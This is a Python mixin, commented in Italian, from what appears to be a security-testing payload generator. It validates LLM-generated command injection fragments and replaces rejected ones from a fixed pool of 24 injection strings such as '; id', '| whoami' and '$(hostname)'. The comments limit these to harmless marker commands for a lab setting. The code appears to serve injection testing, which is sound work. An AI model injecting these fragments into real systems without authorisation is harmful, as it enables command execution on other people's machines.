"""Command injection: realismo + riparazione deterministica (mixin).

Estratto da GeneratorAgent per contenere la lunghezza del file. La logica e'
identica: e' un mixin che GeneratorAgent eredita, quindi tutti i metodi restano
`self.*` e usano gli helper condivisi definiti nella classe principale
(_find_duplicate_id, _find_near_duplicate_id, _add_batch_near_duplicates).

L'offuscamento cmd e' deterministico, quindi anche la riparazione lo e': i
frammenti senza ancora vengono sostituiti da un pool gia' realistico.
"""

from __future__ import annotations

import logging
import random
import re
from typing import Optional

from Models import PayloadCandidate, GenerationResult

logger = logging.getLogger(__name__)

# Command injection: nomi del tipo e controllo di REALISMO del frammento shell.
# Un input di command injection si innesta in un comando gia' avviato
# (es. ping <INPUT>): deve quindi portare un'ancora di concatenazione shell
# (; | && || ` $()) seguita da un comando, altrimenti verrebbe trattato come
# semplice argomento e non "spezzerebbe" nulla. Marker innocui (id, whoami,
# echo ...) sono sufficienti per il laboratorio; niente lettura/modifica file.
_CMD_VULN_NAMES = {"cmd_injection", "command-injection", "command_injection"}
_CMD_ANCHOR_RE = re.compile(r"(?:&&|\|\||;|\||`|\$\()")
_CMD_COMMAND_WORD_RE = re.compile(r"[A-Za-z][A-Za-z0-9_-]*")

# Pool deterministico di frammenti cmd injection diversi tra loro (sotto la
# soglia di similarita') e gia' realistici: usato per la riparazione, cosi' un
# profilo non resta vuoto se il modello produce frammenti senza ancora.
_CMD_INJECTION_POOL = (
    "; id",
    "| whoami",
    "&& hostname",
    "$(id -u)",
    "`uname -a`",
    "; pwd",
    "| id -un",
    "&& echo KOBRA-CMDi",
    "; uname -r",
    "| groups",
    "$(whoami)",
    "; date",
    "&& arch",
    "| uname -m",
    "; echo kobra-marker",
    "`id`",
    "&& uptime",
    "| nproc",
    "; who",
    "$(hostname)",
    "&& printenv PATH",
    "| tty",
    "; uname -s",
    "&& date +%s",
)


class CmdRepairMixin:
    """Realismo e riparazione dei frammenti command injection."""

    @staticmethod
    def _cmd_realism_issues(raw: str) -> list[str]:
        """Respinge i frammenti cmd injection che non sono iniezioni realistiche."""
        text = str(raw or "")
        if not text.strip():
            return ["Frammento command injection vuoto o non testuale."]

        issues: list[str] = []
        if re.search(r"[{}]", text):
            issues.append(
                "Il frammento contiene caratteri spuri ({ o }) estranei a un comando "
                "shell semplice: sono un artefatto da rimuovere."
            )
        # Artefatto tipico del modello: doppio dollaro. In shell $$ e' il PID,
        # quindi $$(cmd) NON e' una command substitution ed e' un errore di
        # sintassi. Va rifiutato e rigenerato.
        if "$$" in text:
            issues.append(
                "Il frammento contiene '$$' (in shell e' il PID, non una command "
                "substitution): $$(cmd) e' malformato. Usa $(cmd) con un solo dollaro."
            )
        # Delimitatori di sostituzione sbilanciati.
        if text.count("$(") != text.count(")") and text.count("$(") > 0:
            issues.append(
                "Command substitution sbilanciata: il numero di '$(' non corrisponde "
                "a quello di ')'."
            )
        if text.count("`") % 2:
            issues.append("Backtick di command substitution non bilanciati.")
        # Deve esistere un'ancora di concatenazione: senza di essa l'input finisce
        # come semplice argomento del comando ospite (es. ping <input>) e non
        # esegue nulla di nuovo.
        if not _CMD_ANCHOR_RE.search(text):
            issues.append(
                "Il frammento non contiene un'ancora di concatenazione shell "
                "(; | && || ` $()): in un comando reale (es. ping <input>) sarebbe "
                "trattato come argomento e non eseguirebbe un comando separato. "
                "Usa es. '; id' oppure '| whoami'."
            )
        # Oltre all'ancora serve un comando vero e proprio (una parola).
        without_anchor = _CMD_ANCHOR_RE.sub(" ", text)
        without_anchor = without_anchor.replace(")", " ")
        if not _CMD_COMMAND_WORD_RE.search(without_anchor):
            issues.append(
                "Dopo l'ancora manca un comando da eseguire: fornisci un comando "
                "innocuo di verifica (es. id, whoami, echo marker)."
            )
        return issues

    def _cmd_batch_issues(self, payloads: list[PayloadCandidate]) -> dict[str, list[str]]:
        """Enforcement di realismo per command injection, indicizzato per ID."""
        issues_by_id: dict[str, list[str]] = {}
        for candidate in payloads:
            realism = self._cmd_realism_issues(candidate.raw)
            if realism:
                issues_by_id[candidate.id] = realism
        return issues_by_id

    def _deterministic_cmd_breakout(
        self,
        payload_id: str,
        current_candidate: PayloadCandidate,
        candidates_by_id: dict[str, PayloadCandidate],
    ) -> Optional[PayloadCandidate]:
        """Sintetizza un frammento cmd realistico e distinto dal pool.

        L'ordine del pool e' mescolato (deterministico solo se config.seed e'
        impostato), cosi' run diverse ottengono frammenti diversi invece di
        pescare sempre i primi in ordine fisso.
        """
        pool = list(_CMD_INJECTION_POOL)
        random.Random(self.config.seed).shuffle(pool) if self.config.seed is not None else random.shuffle(pool)
        for raw in pool:
            replacement = PayloadCandidate(
                id=payload_id,
                raw=raw,
                technique_hint=current_candidate.technique_hint,
                context_hint="iniezione in comando shell",
            )
            if self._find_duplicate_id(replacement, candidates_by_id, excluded_id=payload_id):
                continue
            if self._find_near_duplicate_id(replacement, candidates_by_id, excluded_id=payload_id):
                continue
            if self._cmd_realism_issues(replacement.raw):
                continue
            return replacement
        return None

    def _repair_rejected_cmd_candidates(
        self,
        *,
        result: GenerationResult,
        base_messages: list[dict],
        filter_description: Optional[str],
    ) -> GenerationResult:
        """Ripara i frammenti cmd non realistici con il pool deterministico."""
        candidates_by_id = {candidate.id: candidate for candidate in result.payloads}
        original_order = [candidate.id for candidate in result.payloads]
        issues_by_id = self._cmd_batch_issues(result.payloads)
        rejected_ids = [pid for pid in original_order if issues_by_id.get(pid)]

        # Near-duplicate nel batch iniziale (come per SQLi/XSS).
        self._add_batch_near_duplicates(
            candidates_by_id, original_order, issues_by_id, rejected_ids,
        )

        candidate_errors = dict(getattr(result, "candidate_errors", {}) or {})
        for payload_id in rejected_ids:
            current_candidate = candidates_by_id[payload_id]
            coerced = self._deterministic_cmd_breakout(
                payload_id, current_candidate, candidates_by_id
            )
            if coerced is not None:
                candidates_by_id[payload_id] = coerced
                logger.info(
                    "Candidato cmd injection riparato in modo deterministico: id=%s", payload_id,
                )
                continue
            details = " | ".join(issues_by_id.get(payload_id, [])) or "problema non specificato"
            candidate_errors[payload_id] = f"Riparazione cmd fallita: {details}"
            candidates_by_id.pop(payload_id, None)

        retained = [candidates_by_id[pid] for pid in original_order if pid in candidates_by_id]
        repaired_result = GenerationResult(
            vuln_type=result.vuln_type, context=result.context, payloads=retained,
            model=result.model, temperature=result.temperature,
            raw_model_output=result.raw_model_output,
            dbms=getattr(result, "dbms", "unknown"),
            dbms_errors=dict(getattr(result, "dbms_errors", {}) or {}),
            candidate_errors=candidate_errors,
        )

        final_issues = self._cmd_batch_issues(repaired_result.payloads)
        for failed_id, issues in list(final_issues.items()):
            if issues:
                candidate_errors[failed_id] = "Validazione finale fallita: " + " | ".join(issues)
                repaired_result.payloads = [p for p in repaired_result.payloads if p.id != failed_id]
        repaired_result.candidate_errors = candidate_errors

        logger.info(
            "Validazione cmd injection completata: %d candidati mantenuti, %d errori",
            len(repaired_result.payloads), len(candidate_errors),
        )
        return repaired_result